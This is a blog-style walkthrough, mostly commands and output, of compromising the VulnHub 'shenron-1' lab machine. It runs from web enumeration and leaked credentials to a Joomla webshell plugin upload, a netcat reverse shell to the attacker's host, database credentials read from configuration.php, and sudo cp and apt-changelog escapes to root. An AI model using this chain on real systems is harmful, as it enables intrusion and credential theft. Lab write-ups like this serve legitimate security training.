---
date: 2025-05-28T21:27:19+08:00
title : 'VulnHub-shenron-1'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ feroxbuster -u 'http://192.168.31.194/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -x php,html,txt,zip -C 404,502,403

403      GET        9l       28w      279c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        9l       31w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET       26l      122w     8155c http://192.168.31.194/icons/openlogo-75.png
200      GET      368l      933w    10701c http://192.168.31.194/
301      GET        9l       28w      315c http://192.168.31.194/test => http://192.168.31.194/test/
200      GET       18l       28w      247c http://192.168.31.194/test/password
200      GET      368l      933w    10701c http://192.168.31.194/index.html
301      GET        9l       28w      317c http://192.168.31.194/joomla => http://192.168.31.194/joomla/
301      GET        9l       28w      325c http://192.168.31.194/joomla/modules => http://192.168.31.194/joomla/modules/
301      GET        9l       28w      324c http://192.168.31.194/joomla/images => http://192.168.31.194/joomla/images/
301      GET        9l       28w      323c http://192.168.31.194/joomla/media => http://192.168.31.194/joomla/media/
301      GET        9l       28w      327c http://192.168.31.194/joomla/templates => http://192.168.31.194/joomla/templates/
301      GET        9l       28w      321c http://192.168.31.194/joomla/bin => http://192.168.31.194/joomla/bin/
301      GET        9l       28w      325c http://192.168.31.194/joomla/plugins => http://192.168.31.194/joomla/plugins/
301      GET        9l       28w      326c http://192.168.31.194/joomla/language => http://192.168.31.194/joomla/language/
301      GET        9l       28w      328c http://192.168.31.194/joomla/components => http://192.168.31.194/joomla/components/
301      GET        9l       28w      323c http://192.168.31.194/joomla/cache => http://192.168.31.194/joomla/cache/
301      GET        9l       28w      326c http://192.168.31.194/joomla/includes => http://192.168.31.194/joomla/includes/
301      GET        9l       28w      327c http://192.168.31.194/joomla/libraries => http://192.168.31.194/joomla/libraries/
301      GET        9l       28w      333c http://192.168.31.194/joomla/plugins/content => http://192.168.31.194/joomla/plugins/content/
200      GET        1l        2w       31c http://192.168.31.194/joomla/modules/index.html
301      GET        9l       28w      330c http://192.168.31.194/joomla/plugins/user => http://192.168.31.194/joomla/plugins/user/
...


$ joomscan -u http://192.168.31.194/joomla/
Processing http://192.168.31.194/joomla/ ...

[+] FireWall Detector
[++] Firewall not detected

[+] Detecting Joomla Version
[++] Joomla 3.9.23

[+] Core Joomla Vulnerability
[++] Target Joomla core is not vulnerable

[+] Checking Directory Listing
[++] directory has directory listing :
http://192.168.31.194/joomla/administrator/components
http://192.168.31.194/joomla/administrator/modules
http://192.168.31.194/joomla/administrator/templates
http://192.168.31.194/joomla/images/banners


[+] Checking apache info/status files
[++] Readable info/status files are not found

[+] admin finder
[++] Admin page : http://192.168.31.194/joomla/administrator/

[+] Checking robots.txt existing
[++] robots.txt is found
path : http://192.168.31.194/joomla/robots.txt

Interesting path found from robots.txt
http://192.168.31.194/joomla/joomla/administrator/
http://192.168.31.194/joomla/administrator/
http://192.168.31.194/joomla/bin/
http://192.168.31.194/joomla/cache/
http://192.168.31.194/joomla/cli/
http://192.168.31.194/joomla/components/
http://192.168.31.194/joomla/includes/
http://192.168.31.194/joomla/installation/
http://192.168.31.194/joomla/language/
http://192.168.31.194/joomla/layouts/
http://192.168.31.194/joomla/libraries/
http://192.168.31.194/joomla/logs/
http://192.168.31.194/joomla/modules/
http://192.168.31.194/joomla/plugins/
http://192.168.31.194/joomla/tmp/


[+] Finding common backup files name
[++] Backup files are not found

[+] Finding common log files name
[++] error log is not found

[+] Checking sensitive config.php.x file
[++] Readable config files are not found


Your Report : reports/192.168.31.194/

$ curl 192.168.31.194/test/password
<!DOCTYPE html>
<html>
<head>
        <title>PASSWORD</title>
</head>
<body>
        <h1>LOTS OF INFORMATION ARE HERE ;-)</h1>


        <h1> You Are Very Near .......</h4>

        <!--
         "All The Best"
         Credentials:- "admin:3iqtzi4RhkWANcu@$pa$$"

         -->
</body>
</html>
```

http://192.168.31.194/joomla/administrator/

在这里登录

![截图 1](assets/001.png)

可以通过上传恶意组件进行获得shell

```text
https://github.com/p0dalirius/Joomla-webshell-plugin
```

上传 http://192.168.31.194/joomla/administrator/index.php?option=com_installer&view=install

用 url 上传

```text
$ python -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
192.168.31.194 - - [28/May/2025 09:43:30] "GET /Joomla-webshell-plugin-1.1.zip HTTP/1.0" 200 -

$ curl -X POST 'http://192.168.31.194/joomla/modules/mod_webshell/mod_webshell.php' --data "action=exec&cmd=id"
{"stdout":"uid=33(www-data) gid=33(www-data) groups=33(www-data)\n","stderr":"","exec":"id"}

$ curl -X POST 'http://192.168.31.194/joomla/modules/mod_webshell/mod_webshell.php' --data "action=exec&cmd=busybox nc 192.168.31.187 1234 -e /bin/bash"

(remote) www-data@shenron:/tmp$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@shenron:/tmp$ ss -tunlp
Netid         State          Recv-Q          Send-Q                           Local Address:Port                    Peer Address:Port         Process
udp           UNCONN         0               0                                127.0.0.53%lo:53                           0.0.0.0:*
udp           UNCONN         0               0                        192.168.31.194%enp0s3:68                           0.0.0.0:*
tcp           LISTEN         0               70                                   127.0.0.1:33060                        0.0.0.0:*
tcp           LISTEN         0               151                                  127.0.0.1:3306                         0.0.0.0:*
tcp           LISTEN         0               4096                             127.0.0.53%lo:53                           0.0.0.0:*
tcp           LISTEN         0               128                                    0.0.0.0:22                           0.0.0.0:*
tcp           LISTEN         0               511                                          *:80                                 *:*
tcp           LISTEN         0               128                                       [::]:22                              [::]:*

(remote) www-data@shenron:/tmp$ ./socat TCP-LISTEN:33160,fork TCP4:127.0.0.1:3306 &
[2] 20086
(remote) www-data@shenron:/tmp$ ./socat TCP-LISTEN:33161,fork TCP4:127.0.0.1:33060 &
[3] 20090

$ nmap -sVC -O 192.168.31.194 -p 33160,33161
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-28 10:02 EDT
Nmap scan report for shenron (192.168.31.194)
Host is up (0.00049s latency).

PORT      STATE SERVICE VERSION
33160/tcp open  mysql   MySQL 8.0.22-0ubuntu0.20.04.3
| ssl-cert: Subject: commonName=MySQL_Server_8.0.22_Auto_Generated_Server_Certificate
| Not valid before: 2020-12-12T13:37:19
|_Not valid after:  2030-12-10T13:37:19
|_ssl-date: TLS randomness does not represent time
| mysql-info:
|   Protocol: 10
|   Version: 8.0.22-0ubuntu0.20.04.3
|   Thread ID: 72
|   Capabilities flags: 65535
|   Some Capabilities: ODBCClient, Support41Auth, SupportsLoadDataLocal, LongColumnFlag, IgnoreSigpipes, FoundRows, DontAllowDatabaseTableColumn, SupportsTransactions, Speaks41ProtocolOld, SwitchToSSLAfterHandshake, ConnectWithDatabase, InteractiveClient, LongPassword, IgnoreSpaceBeforeParenthesis, Speaks41ProtocolNew, SupportsCompression, SupportsAuthPlugins, SupportsMultipleStatments, SupportsMultipleResults
|   Status: Autocommit
|   Salt: \x1B\x1Ag\x0E#+\x1B@4{pUsCf6\x13[%J
|_  Auth Plugin Name: caching_sha2_password
33161/tcp open  mysqlx  MySQL X protocol listener
MAC Address: 08:00:27:DF:D0:F1 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.89 seconds

(remote) www-data@shenron:/var/www/html/joomla$ cat configuration.php
<?php
class JConfig {
        public $offline = '0';
        public $offline_message = 'This site is down for maintenance.<br />Please check back again soon.';
        public $display_offline_message = '1';
        public $offline_image = '';
        public $sitename = 'joomla';
        public $editor = 'tinymce';
        public $captcha = '0';
        public $list_limit = '20';
        public $access = '1';
        public $debug = '0';
        public $debug_lang = '0';
        public $debug_lang_const = '1';
        public $dbtype = 'mysqli';
        public $host = 'localhost';
        public $user = 'jenny';
        public $password = 'Mypa$$wordi$notharD@123';
        public $db = 'joomla_db';
        public $dbprefix = 'sotv8_';
        public $live_site = '';
        public $secret = '3xAUrgQhKGZjsund';
        public $gzip = '0';
        public $error_reporting = 'default';
        public $helpurl = 'https://help.joomla.org/proxy?keyref=Help{major}{minor}:{keyref}&lang={langcode}';
...


jenny:Mypa$$wordi$notharD@123

(remote) www-data@shenron:/var/www/html/joomla$ su jenny
Password:Mypa$$wordi$notharD@123
(remote) jenny@shenron:/home/jenny$ id
uid=1001(jenny) gid=1001(jenny) groups=1001(jenny)

(remote) jenny@shenron:/home/jenny$ sudo -l
Matching Defaults entries for jenny on shenron:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User jenny may run the following commands on shenron:
    (shenron) NOPASSWD: /usr/bin/cp

(remote) jenny@shenron:/home/jenny$ find / -user shenron -perm /u=w 2>/dev/null
/home/shenron
/var/opt/password.txt


(remote) www-data@shenron:/var/www/html/joomla$ chmod 777 /dev/pts/0
(remote) jenny@shenron:/home/jenny$ sudo -u shenron /usr/bin/cp /var/opt/password.txt /dev/pts/0
(remote) www-data@shenron:/var/www/html/joomla$ shenron : YoUkNowMyPaSsWoRdIsToStRoNgDeAr

(remote) shenron@shenron:/home/shenron$ id
uid=1002(shenron) gid=1002(shenron) groups=1002(shenron)
(remote) shenron@shenron:/home/shenron$ cat local.txt
098bf43cc909e1f89bb4c910bd31e1d4

(remote) shenron@shenron:/home/shenron$ sudo apt changelog apt
Get:1 https://changelogs.ubuntu.com apt 2.0.2ubuntu0.2 Changelog [470 kB]
Fetched 470 kB in 5s (97.9 kB/s)
!sh
# bash
root@shenron:/home/shenron# cd
root@shenron:~# ls
root.txt
root@shenron:~# cat root.txt

  mmmm  #                                                mmm
 #"   " # mm    mmm   m mm    m mm   mmm   m mm            #
 "#mmm  #"  #  #"  #  #"  #   #"  " #" "#  #"  #           #
     "# #   #  #""""  #   #   #     #   #  #   #   """     #
 "mmm#" #   #  "#mm"  #   #   #     "#m#"  #   #         mm#mm

Your Root Flag Is Here :- aa087b2d466cd593622798c8e972bffb



If You Like This Machine Follow Me On Twitter..
Twitter Handle:-    https://twitter.com/shubhammandloi or @shubhammandloi
```

原页链接（显示文字与地址不同）

```text
https://help.joomla.org/proxy?keyref=Help%7bmajor%7d%7bminor%7d:%7bkeyref%7d&lang=%7blangcode%7d
```
